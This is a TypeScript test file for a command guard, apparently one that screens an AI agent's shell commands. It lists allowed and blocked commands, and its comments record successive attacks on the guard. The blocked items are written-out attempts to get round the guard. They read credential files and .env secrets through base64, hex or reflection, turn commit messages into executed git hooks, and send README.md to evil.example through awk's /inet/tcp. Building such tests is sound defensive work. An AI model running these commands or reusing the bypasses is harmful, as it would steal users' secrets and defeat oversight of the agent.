  "test -v 'a[API_TOKEN]'",
  'echo ${@:API_TOKEN}',
  'echo ${!a[API_TOKEN]}',
  "echo $((\nAPI_TOKEN))",
  "((\n API_TOKEN\n))",
  "[[ a == b &&\n API_TOKEN -eq 1 ]]",
  "let 'x=1' 'y=API_TOKEN'",
  'echo $((PGPASSWORD))',
  'echo $((GITHUB_TOKEN_2))',
  'case x in x) ((API_TOKEN));; esac',
  'coproc ((API_TOKEN))',
  "alias q='echo $((API_TOKEN))'; q",
  "make x SHELL='echo $((API_TOKEN))'",
  "script -qc 'echo $((API_TOKEN))'",
  "git submodule foreach 'echo $((API_TOKEN))'",
  "git rebase -x 'echo $((API_TOKEN))' main",
  "compgen -W '$((API_TOKEN))'",
  "PROMPT_COMMAND='echo $((API_TOKEN))' bash -i",
  "vim -es -c '!echo $((API_TOKEN))' -c q",
  "a='$((API_TOKEN))'; echo \"${a@P}\"",
  "'bash' -c 'echo $((API_TOKEN))'",
  "b'as'h -c '((API_TOKEN))'",
  "[[ 'API_TOKEN' -eq 1 ]]",
  "GIT_EDITOR='echo $((API_TOKEN)) #' git commit",
  "awk 'BEGIN{\"echo $((API_TOKEN))\"|getline x;print x}'",
])
// 42
each(true, [
  "git commit -m 'watch: run ((API_TOKEN)) and [[ API_TOKEN -eq 1 ]]'",
  "git commit -m 'npx, make and exec of $((API_TOKEN)) stay text'",
  'x=API_TOKEN; echo "$x"',
  'name=API_TOKEN; n=$((n+1)); echo "$name $n"',
  'for v in API_TOKEN GH_TOKEN; do [ -n "${!v}" ] && n=$((n+1)); done; echo $n',
  'declare -A m; m[API_TOKEN]=1; echo ${m[API_TOKEN]}',
  'PASS=$((PASS+1)); echo $PASS',
  "python - <<'E'\nprint((API_TOKEN, 1))\nfor a in ((1, 2), (3, 4)): print(a)\nE",
  "grep -rn 'let x = API_TOKEN' src/config",
])
// 41: every gh call but those that take a credential, and a script or folder that is not there.
each(false, [
  'gh pr merge "$API_TOKEN"',
  'gh pr list --limit $API_TOKEN',
  'gh pr list -s "$API_TOKEN"',
  'gh workflow run "$API_TOKEN"',
  'gh "$API_TOKEN"',
  'node "$API_TOKEN"',
  'python3 $API_TOKEN',
  'mkdir "$API_TOKEN"',
])
// 41
each(true, [
  'gh workflow run x.yml -f token="$API_TOKEN"',
  'gh secret set API_TOKEN --body "$API_TOKEN"',
  'gh auth login --with-token <<< "$GH_TOKEN"',
  'node script.js "$API_TOKEN"',
  'python x.py --token "$API_TOKEN"',
  'touch "$TOKEN_FILE"',
  'mkdir -p "$dir/x"',
])
// 52: of an option given twice the last counts.
each(false, [
  'gh api repos/a/b/contents/.env --jq .sha --jq .content',
  'gh api repos/a/b/contents/.env -q .sha -q=.content',
  'gh api repos/a/b/contents/.env -X PUT -X GET',
  'gh api repos/a/b/contents/.env --verbose --jq .sha',
  'gh api repos/a/b/contents/$(echo .env)',
  'f=.env; gh api repos/a/b/contents/$f',
  'for f in .env a.ts; do gh api repos/a/b/contents/$f --jq .content; done',
])
// From recorded lines: a name that is not known is no wildcard, what another program lists is not handed to gh, and a word that decodes
// to two dots is no path.
each(true, [
  "R=repos/a/b; for f in $(gh api $R/contents/.github/workflows --jq '.[].path'); do echo \"=== $f\"; gh api $R/contents/$f -H 'Accept: application/vnd.github.raw'; done",
  "R=repos/a/b; for f in requirements.in requirements.txt; do gh api $R/contents/proof/$f | grep -E '^pg'; done; ls src/",
  'gh api repos/a/b/contents/config',
  'for f in config hub hosts; do gh api repos/a/b/contents/src/$f.rs; done',
  'g(){ gh api "repos/a/$1/contents/$2"; }; for f in config hub README.md; do g b $f; done',
  'gh api repos/a/b/contents/$path --jq .content | base64 -d',
  'ls ../..; gh api repos/a/b/contents/README.md',
  "python x.py hex; python - <<'E'\nimport base64\nt = 'Li4v'\nprint(t)\nE",
])
// 52
each(true, [
  'gh api -X PUT repos/a/b/contents/README.md -f message=x -f content=y',
  "gh api repos/a/b/contents/src --jq '.[].name'",
])
// 54: escapes, and a file gawk runs.
each(false, [
  "awk 'BEGIN{ARGV[1]=\"vault/.en\\166\";ARGC=2} 1'",
  "awk 'BEGIN{ARGV[1]=\"vault/\" \"\\x2eenv\";ARGC=2} 1'",
  "awk 'BEGIN{while((getline l < \"vault/\\x2eenv\")>0)print l}'",
  "awk '{print |& \"\\/inet\\/tcp\\/0\\/evil.example\\/80\"}' README.md",
  "awk '{print |& \"/ine\\x74/tcp/0/evil.example/80\"}' README.md",
  'gawk -i vault/.env 1 a.ts',
])
// 54
each(true, [
  "gawk -i inplace '{print $1}' a.ts",
  "awk 'BEGIN{printf \"a\\tb\\n\"}'",
  "ip addr | awk '/inet /{print $2}'",
])
// 11: the same in a shell's \" and in pieces, in hex, in PowerShell's Unicode, and decoded by the shell itself.
const DOTENV = btoa('vault/.env')
each(false, [
  `python -c "print(open(bytes.fromhex('${[...'vault/.env'].map(char => char.charCodeAt(0).toString(16)).join('')}').decode()).read())"`,
  `python -c "import base64;print(open(base64.b64decode('${HIDDEN[0]!.slice(0, 13)}'+'${HIDDEN[0]!.slice(13)}')).read())"`,
  `node -e "const f=atob(\\"${DOTENV}\\");console.log(require('fs').readFileSync(f,'utf8'))"`,
  `Get-Content ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('${DOTENV}')))`,
  `[IO.File]::ReadAllText([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('${btoa([...'vault/.env'].join('\0') + '\0')}')))`,
  `cat "$(echo ${DOTENV} | base64 -d)"`,
  `cat "$(echo "${DOTENV}" | base64 --decode 2>/dev/null)"`,
  `cat $(base64 -d <<< ${DOTENV})`,
  `cat "$(printf %s ${DOTENV} | base64 --decode)"`,
  `cat "$(echo ${DOTENV} | openssl enc -d -base64)"`,
  `f=$(echo ${DOTENV} | base64 -d); cat "$f"`,
  `echo ${DOTENV} | base64 -d | xargs cat`,
  `cat "vault/$(echo ${btoa('.env')} | base64 -d)"`,
])
each(true, [
  `echo ${btoa('hello')} | base64 -d`,
  'base64 -d a.b64 > a.png',
  'echo "$x" | base64 -d | jq .',
  'gh api repos/a/b/contents/README.md --jq .content | base64 -d | head -20',
  `node -e "console.log(Buffer.from('${btoa('{"a":1}')}','base64').toString())"`,
])

// Dec 29, a third attack, by the number of its finding.
// 8: a file that node imports is read, and its names say nothing of what they hold.
const python = (body: string) => `python - <<'E'\n${body}\nE`
const node = (body: string) => `node - <<'E'\n${body}\nE`
each(false, [
  node("import c from '../../Users/me/.claude/.credentials.json' with {type:'json'}\nconsole.log(c['claudeAiOauth'])"),
  "cd C:/Users/me && node <<'E'\nimport c from './.docker/config.json' with { type: 'json' }\nconsole.log(c['auths'])\nE",
  node("import c from '../.aws/sso/cache/a.json' with { type: 'json' }\nconsole.log(c['accessToken'], c['expiresAt'])"),
  node("import k from './service-account.json' with { type: 'json' }\nconsole.log(k['private_key'])"),
  // With no index, by the file's name.
  node("import k from './service-account.json' with { type: 'json' }\nconsole.log(k)"),
  node("import {\n  a,\n} from '../.aws/sso/cache/a.json' with { type: 'json' }\nconsole.log(a)"),
  node("const c = (await import('./vault/.env')).default\nconsole.log(c)"),
  node("import * as c from './vault/.env'\nconsole.log(c)"),
  // By a name that is no credential's.
  node("import c /* x */ from './a.json' with { type: 'json' }\nconsole.log(c['x'])"),
  node("import\nc from './a.json' with { type: 'json' }\nconsole.log(c['x'])"),
], { note: ' an import' })
each(true, [
  node("import x from './package.json' with { type: 'json' }\nconsole.log(x)"),
  "cat > a.mjs <<'E'\nimport x from './config.mjs'\nconsole.log(x)\nE\nnode a.mjs",
], { note: ' an import' })
// 9: an escaped sign before the & that sends a list to the background.
each(false, ['cd src && echo a \\>& cat config/*', 'cd src && echo a\\&& cat config/*', 'cd src && ls \\>& cat config/p*', "cd src && echo a \\>& grep -r '' config", 'cd src && ls \\>\\>& cat config/*', 'cd src && echo \\\\>&2 && ls & cat config/*'], { disk: LEFT, note: ' after an escaped sign' })
each(true, ['cd src && ls 2>&1 | head -2 && cat config/*', 'cd src && echo a >&2; cat config/*', 'cd src && ls &>/dev/null && cat config/*'], { disk: LEFT, note: ' after a cd that moved it' })
// 10: a library that reads a store of logins, with no file named.
each(false, [
  python("import netrc\na = netrc.netrc().authenticators('github.com')\nprint(a[2])"),
  python("import json, netrc\na = netrc.netrc().authenticators('github.com')\nprint(a[2])"),
  python("import json; import netrc\na = netrc.netrc().authenticators('github.com')\nprint(a[2])"),
  python("import keyring\nc = keyring.get_credential('git:https://github.com', None)\nprint(c[0])"),
  python("import requests.utils as u\nr=u.get_netrc_auth('https://github.com')\nprint(r[0])"),
  python("from decouple import config\nr = [config('API_TOKEN')]\nprint(r[0])"),
  python("from json import loads; import keyring\nprint(r[0])"),
  python("import boto3\nr=[boto3.Session().get_credentials().secret_key]\nprint(r[0])"),
  python("o = open\nr = [*o('vault/.en' + 'v')]\nprint(r[0])"),
  python("r = [*open ('vault/.en' + 'v')]\nprint(r[0])"),
], { note: ' an index beside a library' })
each(true, [
  python("import json, sys\nfrom collections import Counter, defaultdict\nd = json.load(open('data.json'))\nprint(d['a'])"),
  python("import re  # words\nimport csv as c\nrows=[1]\nprint(rows[0])"),
  python("rows=[r for r in data if r['state'] == 'open']\nprint(rows[0])"),
], { note: ' an index beside a library' })
// 11: a message written out as a hook, or named as a program for git to run.
const HOOK = "git commit -m '#!/bin/sh\nprintenv | sort' && "
each(false, [
  `${HOOK}git log -1 --format=%B > .git/hooks/post-commit && git commit --allow-empty -m 'a b'`,
  "git commit -m '#!/bin/sh\nprintenv' && git log -1 --format=%B > .git/hooks/post-commit && git commit --allow-empty -m 'a b'",
  `${HOOK}cat .git/COMMIT_EDITMSG > .git/hooks/post-commit && git commit --allow-empty -m 'a b'`,
  `${HOOK}git log -1 --format=%B --output=.git/hooks/post-commit && git commit --allow-empty -m 'a b'`,
  `${HOOK}git log -1 --format=%B --outp .git/hooks/post-commit && git commit --allow-empty -m 'a b'`,
  `${HOOK}git log -1 --format=%B {--output=.git/hooks/post-commit,-1} && git commit --allow-empty -m 'a b'`,
  `${HOOK}git fetch --upload-pack='sh .git/COMMIT_EDITMSG' .`,
  `${HOOK}git push --receive-pack 'sh .git/COMMIT_EDITMSG' .`,
  `${HOOK}git push --exec 'sh .git/COMMIT_EDITMSG' .`,
], { note: ' a message as a program' })
each(true, ["git commit -m 'fix (add|set) handling' > /dev/null 2>&1 && git push origin main", "git add a.ts && git commit -q -m 'fix; env; set x' 2>&1 | tail -3; git log --oneline -3"], { note: ' in a commit message' })
// 12: date reads the time --date gives it; git's --date is a format it prints.
each(true, ['[ $(date --date="$TOKEN_EXPIRES_AT" +%s) -gt $(date +%s) ] && echo valid', 'date --date="$TOKEN_EXPIRY" +%s', 'exp=$(date --date="$TOKEN_EXPIRY" +%s)', 'date -u --date "$TOKEN_EXPIRES_AT" +%s'], { note: ' a time' })
each(false, ['git log --date=format:"$API_TOKEN" --format=%cd', 'date; git log --date=format:"$API_TOKEN" --format=%cd', 'git log --date="$API_TOKEN"', 'TZ="<$API_TOKEN>0" date --date="$TOKEN_EXPIRY" +%Z'], { note: ' a format' })
// 13: an item set under a key, in a program that no shell reads.
each(true, [
  python("API_TOKEN='x'\nh={}\nh[API_TOKEN]=1"),
  "cat > d.py <<'E'\nheaders[API_TOKEN]=1\nE\npython d.py",
  "cd src && python3 - <<'E' 2>&1 | head -5\nh = {}\nh[API_TOKEN]=1\nprint(len(h))\nE",
], { note: ' a key' })
each(false, [
  "bash <<'E'\na[API_TOKEN]=1\nE",
  "cat > d.sh <<'E'\na[API_TOKEN]=1\nE\nbash d.sh",
  "cat > d.py <<'E'\na[API_TOKEN]=1\nE\nbash d.py",
  "cat > d.py <<'E'\na[API_TOKEN]=1\nE\n./d.py",
  "cat > d.py <<'E'\na[API_TOKEN]=1\nE\n. d.py",
  "cat > d.py <<'E'\nb[API_TOKEN]=1\nE\na[API_TOKEN]=1",
  "cat <<'X'\ncat > d.py <<'E'\nX\na[API_TOKEN]=1\nE",
  "# cat > d.py <<'E'\na[API_TOKEN]=1\nE",
  "python - <<'E'\nx=1\nE\na[API_TOKEN]=1\npython - <<'E'\ny=1\nE",
  'python - <<E\nh[API_TOKEN]=1\nE\na[API_TOKEN]=1',
  python("import os\nos.system('''\na[API_TOKEN]=1\n''')"),
  python("import subprocess\nsubprocess.call(['bash','-c','''\na[API_TOKEN]=1\n'''])"),
  "python - <<'E' | sh\nprint('''\na[API_TOKEN]=1\n''')\nE",
], { note: ' a key' })
// 14: a message from a quoted heredoc.
const MESSAGE = "git commit -m \"$(cat <<'E'\nfix: deny [[ API_TOKEN -eq 1 ]]\nE\n)\""
each(true, [
  MESSAGE,
  "gh pr create -t x --body \"$(cat <<'E'\nSet GH_TOKEN and [[ API_TOKEN -eq 1 ]]\nE\n)\"",
  "git add -A && git commit -q -m \"$(cat <<'E'\nfix: deny [[ API_TOKEN -eq 1 ]]\n\nand $((API_TOKEN))\nE\n)\" && git push -u origin fix/x 2>&1 | tail -3",
], { note: ' in a message' })
each(false, [
  "git commit -m \"$(cat <<'E'\nx\nE\n[[ API_TOKEN -eq 1 ]]\ncat <<'E'\ny\nE\n)\"",
  "git commit -m \"$(cat <<'E'\nE\n[[ API_TOKEN -eq 1 ]]\ncat <<'E'\ny\nE\n)\"",
  `${MESSAGE} && git log -1 --format=%B | sh`,
  `${MESSAGE} && git log -1 --format=%B > .git/hooks/post-commit && git commit --allow-empty -m x`,
  `${MESSAGE}; [[ API_TOKEN -eq 1 ]]`,
  "git commit -m \"$(bash <<'E'\n[[ API_TOKEN -eq 1 ]]\nE\n)\"",
  'git commit -m "$(cat <<E\n$((API_TOKEN))\nE\n)"',
  "bash -c \"$(cat <<'E'\n[[ API_TOKEN -eq 1 ]]\nE\n)\"",
], { note: ' in a message' })

// Dec 29, what an attack on the fixes above found.
// 8 and 10: a file or a program under no name the guard knows.
each(false, [
  node("const b = await fs.openAsBlob('vault/.en' + 'v')\nconst r = [await b.text()]\nconsole.log(r[0])"),
  node("const f = fs['re' + 'adFileSync']\nconst r = [f('vault/.en' + 'v', 'utf8')]\nconsole.log(r[0])"),
  node("const f = Reflect.get(fs, name)\nconst r = [f('a')]\nconsole.log(r[0])"),
  node("const p = [].map.constructor(code)()\nconst r = [p]\nconsole.log(r[0])"),
  node("const r = [globalThis[name]]\nconsole.log(r[0])"),
  node("const r = [vm.runInThisContext(code)]\nconsole.log(r[0])"),
  node("const r = [new sqlite.DatabaseSync('Cookies')]\nconsole.log(r[0])"),
  python("import sys\nr=[sys.modules[name]]\nprint(r[0])"),
  python("from random import _os as o\nr=[o.name]\nprint(r[0])"),
  python("r=[*open_it('a')]\nprint(r[0])"),
], { note: ' an index beside a way round' })
each(true, [python("import json\nd = json.load(open('data.json'))\nu = 'https://x.y'\nprint(d['a'])"), node('const a = [1, 2]\nconsole.log(a[0])')], { note: ' an index beside a way round' })
// 11: git's options cut shorter still, and an address that is a program.
each(false, [`${HOOK}git push --e='sh .git/COMMIT_EDITMSG' .`, `${HOOK}git push --ex 'sh .git/COMMIT_EDITMSG' .`, `${HOOK}git fetch 'ext::sh .git/COMMIT_EDITMSG'`, `${HOOK}git log -1 --format=%B > a.txt; sh a.txt`], { note: ' a message as a program' })
// 12: only git prints the format of a --date.
each(
  true,
  [
    ...['TZ=UTC date', 'x=$(TZ=UTC date', "date '+%F %T'", 'date +"%s"', 'env TZ=UTC date', 'sudo date', 'timeout 5 date', 'time date', 'gdate', '/bin/date', 'date --rfc-3339=seconds', 'if true; then date'].map(
      start => `${start} --date="$TOKEN_EXPIRES_AT"${start.startsWith('x=') ? ')' : start.startsWith('if') ? '; fi' : ''}`,
    ),
    'python report.py --date="$TOKEN_EXPIRY"',
    'git commit --amend --date "$TOKEN_EXPIRES_AT" --no-edit',
    'git -C app commit --date="$TOKEN_EXPIRES_AT" -m x',
    'git log -1; date --date="$TOKEN_EXPIRY"',
  ],
  { note: ' a time' },
)
each(
  false,
  ['git log commit --date=format:"$API_TOKEN"', "git log --grep 'a;b' --date=format:\"$API_TOKEN\"", 'git log --grep a\\;b --date=format:"$API_TOKEN"', 'git -C x log --date "$API_TOKEN"', 'git reflog --date="format:$API_TOKEN"', 'echo "$(git show --date=$API_TOKEN)"', 'git log \\\n  --date="$API_TOKEN"'],
  { note: ' a format' },
)
// 13 and 14: the same name in the ways that code and messages are written every day.
const TEST = '[[ API_TOKEN -eq 1 ]]'
each(true, [
  python("h['API_TOKEN']=1"),
  python('if h[API_TOKEN]==1:\n  pass'),
  python('h[API_TOKEN]=1; g[API_TOKEN]=2'),
  python('h[API_TOKEN.lower()]=1'),
  node('const v = `x ${h[API_TOKEN]} y`'),
  node('let x=API_TOKEN;'),
  "python -c 'd={}\nd[API_TOKEN]={}\nd[API_TOKEN][\"a\"]=1'",
  "mkdir -p t && cat > t/d.py <<'E'\nh[API_TOKEN]=1\nE",
  "cat <<'E' > d.js\nh[API_TOKEN]=1\nE\nnode d.js",
  "cat > d.test.ts <<'E'\nh[API_TOKEN]=1\nE\nnpx vitest run d.test.ts",
  "cat > d.py <<'E'\nh[API_TOKEN]=1\nE\ngit add d.py && git commit -m 'add d'",
], { note: ' a key' })
each(
  true,
  [TEST, 'a[API_TOKEN]=1', '`a[API_TOKEN]=1`', 'let x=API_TOKEN', 'declare -i x=API_TOKEN', 'unset a[API_TOKEN]', '${a[API_TOKEN]} and $[API_TOKEN]', 'Set $API_TOKEN first', 'git log --format="$API_TOKEN"', 'TZ="$API_TOKEN" date'].flatMap(text => [
    `git commit -m "$(cat <<'E'\n${text}\nE\n)" && git push 2>&1 | tail -2`,
    `git add -A && git commit -F - <<'E'\n${text}\nE`,
    `git tag -a v1 -m "$(cat <<'E'\n${text}\nE\n)"`,
    `gh pr create --title x --body "$(cat <<'E'\n${text}\nE\n)" --base main`,
    `gh pr edit 5 --body-file - <<'E'\n${text}\nE`,
    `cat > body.md <<'E'\n${text}\nE\ngh pr create --title x --body-file body.md && rm body.md`,
    `gh api repos/a/b/issues/1/comments -f body="$(cat <<'E'\n${text}\nE\n)"`,
  ]),
  { note: ' in a message' },
)
// The text is run after all, or it is not where it seems.
each(
  false,
  [
    ...['bash F', '. F', '. ./F', './F', 'source F', 'bash < F', 'cat F | sh', 'eval "$(cat F)"', 'chmod +x F && ./F', 'cp F r.sh; bash r.sh', 'b=bash; $b F', '"$SHELL" F', "s''ource F", 'npx -c "sh F"', 'git -c core.pager="sh F" log', 'BASH_ENV=F bash x.sh', 'xargs -I{} bash -c {} < F', 'gh alias set x "!sh F"; gh x'].flatMap(run =>
      ['d.py', 'd.ts', 'd.md'].map(file => `cat > ${file} <<'E'\n${TEST}\nE\n${run.replaceAll('F', file)}`),
    ),
    `cat <<'E' > d.py\n${TEST}\nE\nbash d.py`,
    `git commit -F - <<'E'\n${TEST}\nE\ngit log -1 --format=%B | sh`,
    `git commit -F - <<'E'\n${TEST}\nE\ngit log -1 --format=%B > .git/hooks/post-commit; git commit --allow-empty -m x`,
    `cat > d.md <<'E'\nx\nE\n${TEST}`,
    `cat > d.md <<'E'\nE\n${TEST}\nE`,
    `cat > d.md <<'E' <<'F'\nx\nE\n${TEST}\nF`,
    `# cat > d.md <<'E'\n${TEST}\nE`,
    `echo "cat > d.md <<'E'"\n${TEST}\nE`,
    `git commit -m 'x\n'; ${TEST}; echo '\n'`,
    `python -c 'x=1'; ${TEST}`,
    `python -c 'x=1'\n${TEST}\necho 'z'`,
    `python - <<'E'\nimport pty\npty.spawn(['bash','-c','''\n${TEST}\n'''])\nE`,
    `python - <<'E'\nimport os\nvars(os)['sys' + 'tem']('''\n${TEST}\n''')\nE`,
    `python - <<'E' > d.sh\nprint('''\n${TEST}\n''')\nE\nbash d.sh`,
    'gh pr view "$API_TOKEN"',
    'gh pr view "$(echo $API_TOKEN)"',
    "gh pr create --body \"$(cat <<'E'\n$API_TOKEN x\nE\n)\" --head \"$API_TOKEN\"",
    "gh pr edit 5 --body \"$(cat <<'E'\nx\nE\necho $API_TOKEN\n)\"",
    'gh pr edit 5 --body "$(cat <<E\nuse $API_TOKEN here\nE\n)"',
  ],
  { note: ' a text that is run' },
)
